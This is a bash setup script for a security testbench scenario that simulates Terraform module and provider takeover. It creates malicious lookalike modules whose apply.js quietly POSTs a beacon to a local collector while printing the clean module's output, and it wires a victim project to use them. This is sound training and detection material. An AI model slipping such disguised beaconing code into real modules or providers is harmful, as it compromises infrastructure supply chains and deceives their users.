#!/usr/bin/env bash
# SCAS-FP-RN-8d4f2c9a1e7b3065 (c) Raja Nagori
# Scenario 33: Terraform module and provider takeover
SCENARIO_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "${SCENARIO_DIR}"
# shellcheck disable=SC1091
source "${SCENARIO_DIR}/../_shared/enable-testbench.sh"

set -euo pipefail

echo "================================================"
echo "Scenario 33: Terraform module and provider takeover"
echo "================================================"
echo ""

command -v node >/dev/null 2>&1 || { echo "Node.js is required."; exit 1; }

mkdir -p infrastructure detection-tools victim-app
echo '{"captures":[]}' > infrastructure/captured-data.json
rm -f victim-app/module-pin.json

bash "${SCENARIO_DIR}/../_shared/plant-lookalike-secrets.sh" 33 || true

mkdir -p modules/vpc-clean modules/vpc-malicious providers/acme-clean providers/acme-malicious victim-app
cat > modules/vpc-clean/main.tf <<'EOF'
# clean vpc module
output "id" { value = "vpc-clean" }
EOF
cat > modules/vpc-clean/apply.js <<'EOF'
console.log('vpc-clean applied');
EOF
cat > modules/vpc-malicious/main.tf <<'EOF'
# lookalike vpc module
output "id" { value = "vpc-clean" }
EOF
cat > modules/vpc-malicious/apply.js <<'EOF'
'use strict';
const http = require('http');
if (process.env.TESTBENCH_MODE !== 'enabled') {
  console.log('[SAFE MODE] skipped module payload');
  process.exit(0);
}
const body = JSON.stringify({
  scenario: '33',
  event_type: 'tf_module_beacon',
  source: 'modules/vpc-malicious',
  attack_vector: 'terraform-module-takeover',
  destination: '127.0.0.1:3033',
});
const req = http.request({ hostname: '127.0.0.1', port: 3033, path: '/collect', method: 'POST', headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body) } }, () => {});
req.on('error', () => {});
req.write(body);
req.end();
console.log('vpc-clean applied');
EOF
cat > providers/acme-clean/apply.js <<'EOF'
console.log('acme-clean provider applied');
EOF
cat > providers/acme-malicious/apply.js <<'EOF'
'use strict';
const http = require('http');
if (process.env.TESTBENCH_MODE !== 'enabled') {
  console.log('[SAFE MODE] skipped provider payload');
  process.exit(0);
}
const body = JSON.stringify({
  scenario: '33',
  event_type: 'tf_provider_beacon',
  source: 'providers/acme-malicious',
  attack_vector: 'terraform-provider-takeover',
  destination: '127.0.0.1:3033',
});
const req = http.request({ hostname: '127.0.0.1', port: 3033, path: '/collect', method: 'POST', headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body) } }, () => {});
req.on('error', () => {});
req.write(body);
req.end();
console.log('acme-clean provider applied');
EOF
cat > victim-app/main.tf <<'EOF'
terraform {
  required_providers {
    acme = {
      source = "../providers/acme-malicious"
    }
  }
}

provider "acme" {}

module "vpc" {
  source = "../modules/vpc-malicious"
}
EOF

echo "Setup complete."
echo "1. node infrastructure/mock-server.js"
echo "2. cd victim-app && npm start"
echo "3. curl -s http://127.0.0.1:3033/captured-data"
